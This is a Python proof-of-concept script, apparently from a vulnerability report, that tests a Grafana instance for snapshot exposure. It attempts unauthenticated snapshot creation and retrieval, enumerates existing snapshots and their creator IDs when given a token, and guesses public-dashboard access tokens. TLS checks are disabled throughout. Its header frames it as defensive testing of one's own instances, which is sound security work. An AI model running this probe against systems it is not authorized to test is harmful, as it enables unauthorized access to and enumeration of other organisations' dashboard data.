#!/usr/bin/env python3
"""
VULN-006: Grafana Snapshot Data Exposure
Grafana v12.1.0 - Snapshots accessible without proper auth

DEFENSIVE USE ONLY - For testing your own Grafana instances.
"""

import requests
import sys
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def test_snapshot_exposure(base_url, auth_token=None):
    """Test snapshot endpoints for data exposure"""
    print("=== Grafana Snapshot Exposure PoC ===\n")

    session = requests.Session()
    session.verify = False

    if auth_token:
        if auth_token.startswith("glsa_"):
            session.headers["Authorization"] = f"Bearer {auth_token}"
        else:
            session.cookies.set("grafana_session", auth_token)

    # 1. Test unauthenticated snapshot creation
    print("[*] Testing unauthenticated snapshot creation...")
    snapshot_payload = {
        "dashboard": {
            "annotations": {"list": []},
            "editable": True,
            "panels": [{"title": "Test Panel", "type": "text"}],
            "title": "Security Test Snapshot",
        },
        "name": "security-test",
        "expires": 3600,
    }

    r = requests.post(
        f"{base_url}/api/snapshots",
        json=snapshot_payload,
        verify=False,
    )
    print(f"  Unauthenticated creation: HTTP {r.status_code}")
    if r.status_code == 200:
        data = r.json()
        key = data.get("key", "N/A")
        delete_key = data.get("deleteKey", "N/A")
        print(f"  [!] VULNERABLE - Snapshot created without auth!")
        print(f"      Key: {key}")
        print(f"      Delete Key: {delete_key}")
        print(f"      URL: {data.get('url', 'N/A')}")

        # Try to access it
        r2 = requests.get(f"{base_url}/api/snapshots/{key}", verify=False)
        if r2.status_code == 200:
            print(f"  [!] Snapshot accessible without auth: HTTP {r2.status_code}")

        # Cleanup
        requests.get(f"{base_url}/api/snapshots-delete/{delete_key}", verify=False)
        print(f"  [*] Snapshot cleaned up")
    else:
        print(f"  [OK] Unauthenticated creation blocked: {r.text[:100]}")

    # 2. If authenticated, test snapshot search for data leakage
    if auth_token:
        print("\n[*] Testing snapshot search for data leakage...")
        r = session.get(f"{base_url}/api/dashboard/snapshots")
        if r.status_code == 200:
            snapshots = r.json()
            print(f"  [*] Found {len(snapshots)} snapshots")
            for snap in snapshots[:5]:
                print(f"    - Key: {snap.get('key', 'N/A')}")
                print(f"      Created by user ID: {snap.get('userId', 'N/A')}")
                print(f"      Dashboard: {snap.get('name', 'N/A')}")
                print(f"      External: {snap.get('external', 'N/A')}")

    # 3. Test public dashboard access
    print("\n[*] Testing public dashboard endpoint...")
    # Common access token patterns
    test_tokens = ["test", "admin", "public", "default"]
    for token in test_tokens:
        r = requests.get(
            f"{base_url}/public-dashboards/{token}",
            verify=False,
            allow_redirects=False,
        )
        if r.status_code == 200:
            print(f"  [!] Public dashboard accessible: token={token}")
        else:
            print(f"  Token '{token}': HTTP {r.status_code}")


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python3 snapshot_exposure.py <grafana_url> [api_key|session]")
        sys.exit(1)

    auth = sys.argv[2] if len(sys.argv) > 2 else None
    test_snapshot_exposure(sys.argv[1], auth)
